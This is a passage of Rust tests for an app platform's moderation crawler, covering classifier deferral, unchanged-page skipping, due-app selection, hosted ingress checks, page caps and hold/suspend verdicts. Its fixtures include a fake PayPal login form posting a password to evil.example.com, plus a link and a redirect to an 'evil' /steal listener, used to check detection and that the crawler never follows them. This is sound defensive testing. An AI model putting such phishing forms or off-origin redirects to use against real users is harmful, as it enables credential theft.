        // ...but the same outage does not save a phishing page: heuristic
        // signals suspend without Jev.
        let mut phishing = HashMap::new();
        phishing.insert(
            "/".to_string(),
            MapFetch::page(
                "/",
                "<h1>PayPal login</h1><form action=\"https://evil.example.com/x\">\
                 <input type=\"password\" name=\"p\"></form>",
            ),
        );
        let (result, _) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages: phishing },
            None,
            &test_cfg(),
            2_000_000,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Suspend);
    }

    #[tokio::test]
    async fn busy_gate_defers_the_crawl_without_a_row_or_watermark() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        let mut pages = HashMap::new();
        pages.insert("/".to_string(), MapFetch::page("/", "<h1>Still here</h1>"));
        let app = load_app(&pool, "a").await;
        // Zero classifier slots: every Jev attempt defers without touching
        // the network, as if a pre-live gate held them all.
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = "http://127.0.0.1:1".to_string();
        let jev = JevClient::new_with_slots(config, 0).unwrap();
        let (result, effects) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        // Error-shaped, but nothing lands: no check row (the admin queue
        // never sees a deferral), no watermark touch, no side effects — the
        // app stays due, so the next sweep retries with Jev.
        assert_eq!(result.verdict, CrawlVerdict::Error);
        assert!(result.findings.is_empty());
        assert!(effects.email_to.is_none());
        assert!(!effects.stop_fleet && !effects.purge_host);
        let rows: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM moderation_check")
            .fetch_one(&pool)
            .await
            .unwrap();
        assert_eq!(rows, 0, "a deferral writes no check row");
        let (watermark,): (Option<i64>,) =
            sqlx::query_as("SELECT last_crawl_at FROM app WHERE id = 'a'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(watermark, None, "a deferral never advances the watermark");
        assert_eq!(
            load_app(&pool, "a").await.moderation_state,
            ModerationState::Ok
        );
    }

    #[tokio::test]
    async fn unchanged_pages_skip_jev_and_write_no_row() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                (
                    200,
                    crate::moderation::jev::fake::envelope(
                        crate::moderation::jev::fake::clear_answers(body),
                    ),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        let pages = || {
            let mut map = HashMap::new();
            map.insert("/".to_string(), MapFetch::page("/", "<h1>Same</h1>"));
            map
        };
        let app = load_app(&pool, "a").await;
        let (first, _) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages: pages() },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert!(!first.skipped_unchanged);
        assert_eq!(server.calls(), 1);
        let (second, _) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages: pages() },
            Some(&jev),
            &test_cfg(),
            2_000_000,
        )
        .await
        .unwrap();
        assert!(second.skipped_unchanged, "identical pages skip Jev");
        assert_eq!(server.calls(), 1, "no second Jev call for unchanged pages");
        let (rows,): (i64,) =
            sqlx::query_as("SELECT COUNT(*) FROM moderation_check WHERE app_id = 'a'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(rows, 1, "the skipped crawl writes no new check row");
    }

    #[tokio::test]
    async fn pages_hashed_under_a_previous_model_version_recrawl_once() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "a", "shop").await;
        let server = crate::moderation::jev::fake::FakeJev::start(std::sync::Arc::new(
            |body: &serde_json::Value| {
                (
                    200,
                    crate::moderation::jev::fake::envelope(
                        crate::moderation::jev::fake::clear_answers(body),
                    ),
                )
            },
        ))
        .await;
        let mut config = crate::moderation::jev::JevConfig::new(
            "test-account".to_string(),
            "test-token".to_string(),
            "outer".to_string(),
        );
        config.api_base = server.base_url.clone();
        config.timeout = Duration::from_millis(500);
        let jev = JevClient::new(config).unwrap();
        let pages = || {
            let mut map = HashMap::new();
            map.insert("/".to_string(), MapFetch::page("/", "<h1>Same</h1>"));
            map
        };
        let app = load_app(&pool, "a").await;
        let (first, _) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages: pages() },
            Some(&jev),
            &test_cfg(),
            1_000_000,
        )
        .await
        .unwrap();
        assert!(!first.skipped_unchanged);
        assert_eq!(server.calls(), 1);
        // Rewrite the stored hash to the pre-version shape: the next sweep
        // must not trust the previous model's pass.
        let (scores,): (Option<String>,) =
            sqlx::query_as("SELECT scores FROM moderation_check WHERE app_id = 'a' ORDER BY created_at DESC LIMIT 1")
                .fetch_one(&pool)
                .await
                .unwrap();
        let mut value: serde_json::Value =
            serde_json::from_str(scores.as_deref().unwrap_or("{}")).unwrap();
        value["pages_hash"] = serde_json::json!("legacy-unversioned-hash");
        sqlx::query("UPDATE moderation_check SET scores = ?1 WHERE app_id = 'a'")
            .bind(value.to_string())
            .execute(&pool)
            .await
            .unwrap();
        let (second, _) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages: pages() },
            Some(&jev),
            &test_cfg(),
            2_000_000,
        )
        .await
        .unwrap();
        assert!(
            !second.skipped_unchanged,
            "a previous-model hash never skips Jev"
        );
        assert_eq!(server.calls(), 2, "unchanged pages re-classify once");
        let (third, _) = crawl_app(
            &pool,
            &app,
            &MapFetch { pages: pages() },
            Some(&jev),
            &test_cfg(),
            3_000_000,
        )
        .await
        .unwrap();
        assert!(
            third.skipped_unchanged,
            "the new versioned hash skips again"
        );
        assert_eq!(server.calls(), 2);
    }

    #[tokio::test]
    async fn due_selection_covers_fresh_deploys_reports_and_cadence() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "fresh", "fresh").await;
        insert_app(&pool, "recent", "recent").await;
        insert_app(&pool, "stale", "stale").await;
        // `recent` crawled a minute ago, `stale` a week ago (public app).
        // Wall-clock-scale values: the public cadence is a day in ms.
        let now = 20_000_000_000;
        let recent_at = now - 60_000;
        let stale_at = now - 8 * 86_400_000;
        sqlx::query("UPDATE app SET visibility = 'public', last_crawl_at = ?1 WHERE id = 'recent'")
            .bind(recent_at)
            .execute(&pool)
            .await
            .unwrap();
        sqlx::query("UPDATE app SET visibility = 'public', last_crawl_at = ?1 WHERE id = 'stale'")
            .bind(stale_at)
            .execute(&pool)
            .await
            .unwrap();
        let due = due_apps(&pool, &test_cfg(), now).await.unwrap();
        let slugs: HashSet<String> = due.into_iter().map(|a| a.slug).collect();
        // `fresh` never crawled (the post-deploy case: due immediately, well
        // under the M2 60 s bound); `stale` is past the daily public cadence.
        assert!(slugs.contains("fresh"), "{slugs:?}");
        assert!(slugs.contains("stale"), "{slugs:?}");
        assert!(!slugs.contains("recent"), "{slugs:?}");
        // An unreviewed report makes even a freshly-crawled app due again.
        record_report(&pool, "recent", None, "spam", "bad links", now)
            .await
            .unwrap();
        let due = due_apps(&pool, &test_cfg(), now).await.unwrap();
        let slugs: HashSet<String> = due.into_iter().map(|a| a.slug).collect();
        assert!(
            slugs.contains("recent"),
            "a report re-crawls the app: {slugs:?}"
        );
    }

    #[test]
    fn report_reasons_are_fixed_and_bounded() {
        assert!(normalize_report("phishing", "fake login page").is_ok());
        assert!(normalize_report("Phishing ", "x").is_ok());
        assert!(normalize_report("hate", "x").is_err());
        assert!(normalize_report("spam", "   ").is_err());
        assert!(normalize_report("other", &"x".repeat(4001)).is_err());
    }

    #[test]
    fn form_parsing_decodes_fields() {
        let fields = parse_form(b"reason=phishing&details=fake+login+%3Cpage%3E");
        assert_eq!(fields.get("reason").map(String::as_str), Some("phishing"));
        assert_eq!(
            fields.get("details").map(String::as_str),
            Some("fake login <page>")
        );
        assert_eq!(url_decode("a%2Fb+c"), "a/b c");
    }
    async fn insert_hosted_app(pool: &SqlitePool, id: &str, slug: &str, project: &str) {
        let n = APP_NO.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
        sqlx::query(
            "INSERT INTO app (id, slug, owner_id, uid, port, internal_port, last_activity_at, \
             created_at, platform, noite_project_id, visibility) \
             VALUES (?1, ?2, 'o', ?3, ?4, ?5, 0, 0, 'noite', ?6, 'public')",
        )
        .bind(id)
        .bind(slug)
        .bind(40_000 + n)
        .bind(20_000 + n * 2)
        .bind(20_001 + n * 2)
        .bind(project)
        .execute(pool)
        .await
        .unwrap();
        sqlx::query(
            "INSERT INTO app_hosted_policy (app_id, generation, ready_generation, applied_index, \
             demote_domains, updated_at) VALUES (?1, 1, 1, 'index', 0, 0)",
        )
        .bind(id)
        .execute(pool)
        .await
        .unwrap();
    }

    /// A hosted app for the pure selection tests; the database-backed tests
    /// use `insert_hosted_app` + `load_app` instead.
    fn noite_app() -> crate::apps::App {
        crate::apps::App {
            id: "h".to_string(),
            slug: "hosted".to_string(),
            owner_id: "o".to_string(),
            name: None,
            uid: Some(1),
            port: Some(19000),
            internal_port: Some(19001),
            visibility: crate::apps::Visibility::Public,
            moderation_state: ModerationState::Ok,
            desired_state: crate::apps::serving::DesiredState::Running,
            paused_reason: None,
            asleep_since: None,
            last_request_at: None,
            last_deploy_sha: None,
            last_activity_at: 0,
            expired_at: None,
            downgraded_stopped_at: None,
            created_at: 0,
            always_on: false,
            access_mode: crate::access::AccessMode::Open,
            access_hash: None,
            access_version: 0,
            adults_only: false,
            notify_owner: true,
            notify_token_gen: 0,
            browser_telemetry: false,
            platform: crate::platform::PlatformKind::Noite,
            noite_project_id: Some("p".to_string()),
            preview_sha: None,
            preview_updated_at: None,
            preview_port: None,
            preview_internal_port: None,
        }
    }

    /// An ingress handle with no proof yet: the state every hosted fetch
    /// must refuse. `attest_for_tests` stands in for a successful probe.
    fn crawl_ingress() -> Arc<EdgeIngress> {
        EdgeIngress::new(crate::platform::ingress::EdgeIngressConfig {
            ready_url: "http://127.0.0.1:9/ready".to_string(),
            expected_bind: "127.0.0.1:9".to_string(),
            trusted_uid: 1,
            socket: None,
        })
    }

    fn test_fetch(edge_base: &str, ingress: Arc<EdgeIngress>) -> EdgeFetch {
        EdgeFetch::with_client(
            EdgeHttpClient::new(edge_base).unwrap(),
            "shop.outer.test",
            ingress,
            Duration::from_secs(5),
        )
    }

    fn hosted_crawl(edge_base: &str, ingress: Option<Arc<EdgeIngress>>) -> HostedCrawl {
        HostedCrawl {
            edge_client: EdgeHttpClient::new(edge_base).ok(),
            apps_domain: "outer.test".to_string(),
            edge_ready: ingress,
            noite: None,
        }
    }

    /// No hosted page is fetched without the shared ingress proof: a
    /// missing handle and an unproven one both refuse, and neither falls
    /// back to the app's native loopback port.
    #[tokio::test]
    async fn hosted_crawl_refuses_without_a_fresh_ingress_proof() {
        let app = noite_app();
        let timeout = Duration::from_secs(5);
        assert!(
            fetch_for(
                &app,
                Some(&hosted_crawl("http://127.0.0.1:9", None)),
                timeout
            )
            .is_none(),
            "a configured edge without the shared proof handle must refuse"
        );
        let unproven = crawl_ingress();
        assert!(unproven.is_ready().is_err());
        assert!(
            fetch_for(
                &app,
                Some(&hosted_crawl("http://127.0.0.1:9", Some(unproven))),
                timeout
            )
            .is_none(),
            "an unproven ingress must refuse, never scan the native port"
        );
    }

    /// The same shared handle resumes the crawl when a probe restores a
    /// fresh proof; the crawl holds no copy of the readiness decision.
    #[tokio::test]
    async fn hosted_crawl_resumes_when_the_shared_proof_returns() {
        let app = noite_app();
        let ingress = crawl_ingress();
        let hosted = hosted_crawl("http://127.0.0.1:9", Some(ingress.clone()));
        assert!(fetch_for(&app, Some(&hosted), Duration::from_secs(5)).is_none());
        ingress.attest_for_tests();
        let (fetch, root) = fetch_for(&app, Some(&hosted), Duration::from_secs(5))
            .expect("a fresh proof resumes the hosted crawl");
        assert!(matches!(fetch, CrawlFetch::Hosted(_)));
        assert_eq!(root, "https://hosted.outer.test/");
    }

    /// The hosted path is one explicit hop to Noite's edge with the app's
    /// public Host and the trusted forwarded address; a ready proof fetches
    /// the app, and an off-origin link never reaches another origin.
    #[tokio::test]
    async fn ready_hosted_crawl_fetches_the_edge_and_skips_off_origin_links() {
        let (_dir, pool) = test_pool().await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        let app = load_app(&pool, "hosted-1").await;
        let evil = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let evil_addr = evil.local_addr().unwrap();
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let (tx, rx) = tokio::sync::oneshot::channel();
        tokio::spawn(async move {
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let Ok((mut sock, _)) = listener.accept().await else {
                return;
            };
            let mut buf = vec![0u8; 2048];
            let read = sock.read(&mut buf).await.unwrap_or(0);
            let _ = tx.send(String::from_utf8_lossy(&buf[..read]).to_ascii_lowercase());
            let body = format!(
                "<html><body><p>PROFANE WORD</p><a href=\"http://{evil_addr}/steal\">away</a></body></html>"
            );
            let _ = sock
                .write_all(
                    format!(
                        "HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                        body.len()
                    )
                    .as_bytes(),
                )
                .await;
        });
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let hosted = hosted_crawl(&format!("http://{addr}"), Some(ingress));
        let (fetch, root) = fetch_for(&app, Some(&hosted), Duration::from_secs(5)).unwrap();
        assert_eq!(root, "https://hosted-one.outer.test/");
        let (_fake, jev) = profane_jev().await;
        let (result, _effects) = crawl_app_at(
            &pool,
            &app,
            &fetch,
            Some(&jev),
            &test_cfg(),
            crate::apps::now_ms(),
            &root,
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Hold);
        assert_eq!(
            result.pages_crawled, 1,
            "the off-origin link is not fetched"
        );
        let request = rx.await.unwrap();
        assert!(request.starts_with("get / "), "{request}");
        assert!(request.contains("host: hosted-one.outer.test"), "{request}");
        assert!(request.contains("x-forwarded-for: 127.0.0.1"), "{request}");
        assert!(
            tokio::time::timeout(Duration::from_millis(200), evil.accept())
                .await
                .is_err(),
            "an off-origin link must never be fetched"
        );
    }

    /// A redirect cannot steer a crawl to another origin: the fetch reports
    /// the 3xx itself and never dials the location.
    #[tokio::test]
    async fn hosted_edge_fetch_does_not_follow_redirects() {
        let evil = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let evil_addr = evil.local_addr().unwrap();
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let Ok((mut sock, _)) = listener.accept().await else {
                return;
            };
            let mut buf = vec![0u8; 2048];
            let _ = sock.read(&mut buf).await;
            let _ = sock
                .write_all(
                    format!(
                        "HTTP/1.1 302 Found\r\nlocation: http://{evil_addr}/steal\r\ncontent-length: 0\r\nconnection: close\r\n\r\n"
                    )
                    .as_bytes(),
                )
                .await;
        });
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let fetch = test_fetch(&format!("http://{addr}"), ingress);
        let page = fetch.fetch("/").await.unwrap();
        assert_eq!(page.status, 302);
        assert!(
            tokio::time::timeout(Duration::from_millis(200), evil.accept())
                .await
                .is_err(),
            "the crawl never follows a redirect to another origin"
        );
    }

    /// The fetch budget is a read budget, not a post-hoc truncation: a
    /// streamed answer with no `Content-Length` that keeps the connection
    /// open after the cap returns at once and drops the socket instead of
    /// waiting for the rest of the body or a sentinel.
    #[tokio::test]
    async fn hosted_crawl_stops_reading_at_the_page_cap() {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let (eof_tx, eof_rx) = tokio::sync::oneshot::channel();
        tokio::spawn(async move {
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            let Ok((mut sock, _)) = listener.accept().await else {
                return;
            };
            let mut buf = vec![0u8; 2048];
            let _ = sock.read(&mut buf).await;
            // No `Content-Length`: only the connection delimits the body.
            // Write exactly the cap and then hold the connection open, never
            // sending the tail. A fetch that buffers the whole body can only
            // end by its timeout; one that stops at the cap returns and its
            // dropped response closes this socket.
            let mut body = b"<html><body><p>PROFANE WORD</p>".to_vec();
            body.resize(MAX_PAGE_BYTES, b'A');
            assert_eq!(body.len(), MAX_PAGE_BYTES);
            sock.write_all(
                b"HTTP/1.1 200 OK\r\ncontent-type: text/html\r\nconnection: close\r\n\r\n",
            )
            .await
            .unwrap();
            sock.write_all(&body).await.unwrap();
            let mut tail = [0u8; 32];
            let eof = matches!(
                tokio::time::timeout(Duration::from_secs(2), sock.read(&mut tail)).await,
                Ok(Ok(0))
            );
            let _ = eof_tx.send(eof);
        });
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let fetch = test_fetch(&format!("http://{addr}"), ingress);
        let page = tokio::time::timeout(Duration::from_secs(3), fetch.fetch("/"))
            .await
            .expect("a capped body returns instead of waiting for the rest")
            .unwrap();
        assert_eq!(page.status, 200);
        assert_eq!(page.content_type, "text/html");
        assert_eq!(page.body.len(), MAX_PAGE_BYTES);
        assert!(
            page.body.starts_with(b"<html><body><p>PROFANE WORD</p>"),
            "the budget keeps the page prefix"
        );
        assert!(
            hosted_page_is_evidence(&page),
            "a capped 200 page is still app content"
        );
        assert!(
            eof_rx.await.unwrap(),
            "the crawl drops the connection once its budget is spent"
        );
    }

    /// Short, exactly-capped, empty and incomplete bodies keep their
    /// classification: a short page is read, an empty 200 is not app
    /// evidence, and a body that ends before its declared length is an
    /// error rather than a short page.
    #[tokio::test]
    async fn hosted_crawl_keeps_short_exact_and_incomplete_bodies_honest() {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let short_body = b"<h1>short page</h1>".to_vec();
        let bodies = vec![
            short_body.clone(),
            vec![b'A'; MAX_PAGE_BYTES],
            Vec::new(),
            vec![b'B'; 64],
        ];
        let lengths = vec![
            short_body.len(),
            MAX_PAGE_BYTES,
            0,
            // Declares the full cap but sends only 64 bytes, then closes.
            MAX_PAGE_BYTES,
        ];
        tokio::spawn(async move {
            use tokio::io::{AsyncReadExt, AsyncWriteExt};
            for (body, length) in bodies.into_iter().zip(lengths) {
                let Ok((mut sock, _)) = listener.accept().await else {
                    return;
                };
                let mut buf = vec![0u8; 2048];
                let _ = sock.read(&mut buf).await;
                let headers = format!(
                    "HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: {length}\r\nconnection: close\r\n\r\n"
                );
                let _ = sock.write_all(headers.as_bytes()).await;
                let _ = sock.write_all(&body).await;
                let _ = sock.shutdown().await;
            }
        });
        let ingress = crawl_ingress();
        ingress.attest_for_tests();
        let fetch = test_fetch(&format!("http://{addr}"), ingress);
        let short = fetch.fetch("/short").await.unwrap();
        assert_eq!(short.body, short_body);
        assert!(hosted_page_is_evidence(&short));
        let exact = fetch.fetch("/exact").await.unwrap();
        assert_eq!(exact.body.len(), MAX_PAGE_BYTES);
        let empty = fetch.fetch("/empty").await.unwrap();
        assert!(empty.body.is_empty());
        assert!(
            !hosted_page_is_evidence(&empty),
            "an empty 200 never certifies app content"
        );
        assert!(
            fetch.fetch("/incomplete").await.is_err(),
            "an incomplete body is an error, not a short page"
        );
    }

    /// Hosted apps join the scheduled sweep only with the explicit opt-in;
    /// their readiness is the hosted row, not a local deploy sha.
    #[tokio::test]
    async fn hosted_apps_are_due_only_when_enabled() {
        let (_dir, pool) = test_pool().await;
        insert_app(&pool, "native-1", "native-one").await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        let now = crate::apps::now_ms();

        let due = due_apps(&pool, &test_cfg(), now).await.unwrap();
        let slugs: HashSet<String> = due.into_iter().map(|a| a.slug).collect();
        assert!(slugs.contains("native-one"), "{slugs:?}");
        assert!(!slugs.contains("hosted-one"), "hosted is opt-in: {slugs:?}");

        let mut cfg = test_cfg();
        cfg.hosted = true;
        let due = due_apps(&pool, &cfg, now).await.unwrap();
        let slugs: HashSet<String> = due.into_iter().map(|a| a.slug).collect();
        assert!(slugs.contains("hosted-one"), "{slugs:?}");
    }

    /// A verdict computed while classifying an older hosted release must
    /// never suspend after a cleaner release took over: discard it without
    /// a crawl check row or watermark, leaving the abuse report queued so
    /// the next sweep re-crawls the new release.
    #[tokio::test]
    async fn hosted_release_move_during_classification_discards_verdict_and_keeps_report_queued() {
        let (_dir, pool) = test_pool().await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        let app = load_app(&pool, "hosted-1").await;
        let now = crate::apps::now_ms();
        sqlx::query("UPDATE app SET last_crawl_at = ?1 WHERE id = 'hosted-1'")
            .bind(now)
            .execute(&pool)
            .await
            .unwrap();
        record_report(&pool, "hosted-1", None, "spam", "bad links", now + 1)
            .await
            .unwrap();
        let release = std::sync::Arc::new(std::sync::Mutex::new(Some("release-old".to_string())));
        let (_fake, jev) = suspend_jev(Some(release.clone()), "release-new").await;
        let fetch = ReleaseFetch {
            pages: HashMap::from([(
                "/".to_string(),
                MapFetch::page(
                    "/",
                    "<html><body><p>severely harmful content</p></body></html>",
                ),
            )]),
            release,
        };
        let (result, effects) = crawl_app_at(
            &pool,
            &app,
            &fetch,
            Some(&jev),
            &test_cfg(),
            now + 2,
            "https://hosted-one.outer.test/",
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Error);
        assert!(result.findings.is_empty());
        assert!(effects.email_to.is_none());
        assert!(!effects.stop_fleet);
        let state: String =
            sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(state, "ok", "the stale suspend verdict must not apply");
        let crawl_checks: i64 = sqlx::query_scalar(
            "SELECT COUNT(*) FROM moderation_check \
             WHERE app_id = 'hosted-1' AND stage = 'crawl'",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!(crawl_checks, 0, "a discarded verdict writes no crawl row");
        let reports_open: i64 = sqlx::query_scalar(
            "SELECT COUNT(*) FROM moderation_check \
             WHERE app_id = 'hosted-1' AND stage = 'report' AND reviewed_by IS NULL",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!(reports_open, 1, "the abuse report stays queued");
        let crawled: Option<i64> =
            sqlx::query_scalar("SELECT last_crawl_at FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(crawled, Some(now), "the watermark is untouched");
        let mut cfg = test_cfg();
        cfg.hosted = true;
        let due = due_apps(&pool, &cfg, now + 2).await.unwrap();
        assert!(
            due.iter().any(|app| app.id == "hosted-1"),
            "the queued report re-crawls the newer release: {due:?}"
        );
    }

    /// The same crawl applies its verdict when the bound release is still
    /// serving, and records which release the verdict belonged to.
    #[tokio::test]
    async fn hosted_release_unchanged_applies_its_verdict() {
        let (_dir, pool) = test_pool().await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        let app = load_app(&pool, "hosted-1").await;
        let release = std::sync::Arc::new(std::sync::Mutex::new(Some("release-same".to_string())));
        let (_fake, jev) = suspend_jev(None, "unused").await;
        let fetch = ReleaseFetch {
            pages: HashMap::from([(
                "/".to_string(),
                MapFetch::page(
                    "/",
                    "<html><body><p>severely harmful content</p></body></html>",
                ),
            )]),
            release,
        };
        let now = crate::apps::now_ms();
        let (result, effects) = crawl_app_at(
            &pool,
            &app,
            &fetch,
            Some(&jev),
            &test_cfg(),
            now,
            "https://hosted-one.outer.test/",
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Suspend);
        assert!(effects.stop_fleet);
        let state: String =
            sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(state, "suspended");
        let (verdict, scores): (String, Option<String>) = sqlx::query_as(
            "SELECT verdict, scores FROM moderation_check \
             WHERE app_id = 'hosted-1' AND stage = 'crawl'",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!(verdict, "suspend");
        let scores: serde_json::Value = serde_json::from_str(scores.as_deref().unwrap()).unwrap();
        assert_eq!(scores["release"], "release-same");
    }

    /// The crawl predicates are the same ones native deploys use, and a
    /// hosted hold writes the durable local state plus the existing policy
    /// generation the reconcile sweep applies to Noite.
    #[tokio::test]
    async fn hosted_crawl_holds_and_bumps_the_policy_generation() {
        let (_dir, pool) = test_pool().await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        let app = load_app(&pool, "hosted-1").await;
        let (_fake, jev) = profane_jev().await;
        let fetch = MapFetch {
            pages: HashMap::from([(
                "/".to_string(),
                MapFetch::page("/", "<html><body><p>PROFANE WORD</p></body></html>"),
            )]),
        };
        let now = crate::apps::now_ms();
        let (result, _effects) = crawl_app_at(
            &pool,
            &app,
            &fetch,
            Some(&jev),
            &test_cfg(),
            now,
            "https://hosted-one.outer.test/",
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Hold);
        let state: String =
            sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(state, "held");
        let (generation, ready): (i64, i64) = sqlx::query_as(
            "SELECT generation, ready_generation FROM app_hosted_policy WHERE app_id = 'hosted-1'",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!(
            (generation, ready),
            (2, 1),
            "the hold is a pending generation"
        );
    }

    /// A hosted fetch failure fails open like a native one: no state change,
    /// no generation bump, and the watermark stays so the next sweep retries.
    #[tokio::test]
    async fn hosted_fetch_failure_fails_open() {
        let (_dir, pool) = test_pool().await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        let app = load_app(&pool, "hosted-1").await;
        let (_fake, jev) = profane_jev().await;
        let fetch = MapFetch {
            pages: HashMap::new(),
        };
        let now = crate::apps::now_ms();
        let (result, _) = crawl_app_at(
            &pool,
            &app,
            &fetch,
            Some(&jev),
            &test_cfg(),
            now,
            "https://hosted-one.outer.test/",
        )
        .await
        .unwrap();
        assert_eq!(result.verdict, CrawlVerdict::Error);
        let state: String =
            sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert_eq!(state, "ok");
        let generation: i64 = sqlx::query_scalar(
            "SELECT generation FROM app_hosted_policy WHERE app_id = 'hosted-1'",
        )
        .fetch_one(&pool)
        .await
        .unwrap();
        assert_eq!(generation, 1);
        let crawled: Option<i64> =
            sqlx::query_scalar("SELECT last_crawl_at FROM app WHERE id = 'hosted-1'")
                .fetch_one(&pool)
                .await
                .unwrap();
        assert!(crawled.is_none(), "an error leaves the watermark alone");
    }

    /// A Noite state page or an edge refusal is not app content: no pass
    /// check, no lift and no lift email, and the watermark stays so the next
    /// attempt retries.
    #[tokio::test]
    async fn hosted_gate_or_deny_response_is_not_evidence() {
        let (_dir, pool) = test_pool().await;
        let (_fake, jev) = clean_jev().await;
        let now = crate::apps::now_ms();
        for (id, slug, status, body) in [
            (
                "hosted-held",
                "hosted-held",
                503u16,
                "<!doctype html><title>On hold</title><h1>On hold</h1>\
                 <p>This app is currently on hold. The page retries by itself.</p>",
            ),
            (
                "hosted-deny",
                "hosted-deny",
                403u16,
                "This app is unavailable",
            ),
        ] {
            insert_hosted_app(&pool, id, slug, "proj").await;
            set_state(&pool, id, "held").await;
            let app = load_app(&pool, id).await;
            let fetch = MapFetch {
                pages: HashMap::from([(
                    "/".to_string(),
                    FetchedPage {
                        path: "/".to_string(),
                        status,
                        content_type: "text/html".to_string(),
                        body: body.as_bytes().to_vec(),
                    },
                )]),
            };
            let (result, effects) = crawl_app_at(
                &pool,
                &app,
                &fetch,
                Some(&jev),
                &test_cfg(),
                now,
                &format!("https://{slug}.outer.test/"),
            )
            .await
            .unwrap();
            assert_eq!(result.verdict, CrawlVerdict::Error, "{slug}");
            assert_eq!(result.pages_crawled, 0, "{slug}");
            assert!(effects.email_to.is_none(), "{slug}: no lift email");
            let state: String =
                sqlx::query_scalar("SELECT moderation_state FROM app WHERE id = ?1")
                    .bind(id)
                    .fetch_one(&pool)
                    .await
                    .unwrap();
            assert_eq!(state, "held", "{slug}: no lift");
            let checks: i64 =
                sqlx::query_scalar("SELECT COUNT(*) FROM moderation_check WHERE app_id = ?1")
                    .bind(id)
                    .fetch_one(&pool)
                    .await
                    .unwrap();
            assert_eq!(checks, 0, "{slug}: a gate page writes no check");
            let crawled: Option<i64> =
                sqlx::query_scalar("SELECT last_crawl_at FROM app WHERE id = ?1")
                    .bind(id)
                    .fetch_one(&pool)
                    .await
                    .unwrap();
            assert!(crawled.is_none(), "{slug}: no watermark");
        }
    }

    /// A genuine 200 app page still evaluates and records its check, but a
    /// clean hosted crawl cannot lift the hold: only admin review does.
    #[tokio::test]
    async fn hosted_clean_crawl_evaluates_without_lifting_the_hold() {
        let (_dir, pool) = test_pool().await;
        insert_hosted_app(&pool, "hosted-1", "hosted-one", "proj-1").await;
        set_state(&pool, "hosted-1", "held").await;
        let app = load_app(&pool, "hosted-1").await;
        let (_fake, jev) = clean_jev().await;
        let fetch = MapFetch {
            pages: HashMap::from([(
                "/".to_string(),
                MapFetch::page("/", "<h1>Grocery list</h1><p>milk, eggs</p>"),
            )]),
        };
        let now = crate::apps::now_ms();
        let (result, effects) = crawl_app_at(
            &pool,
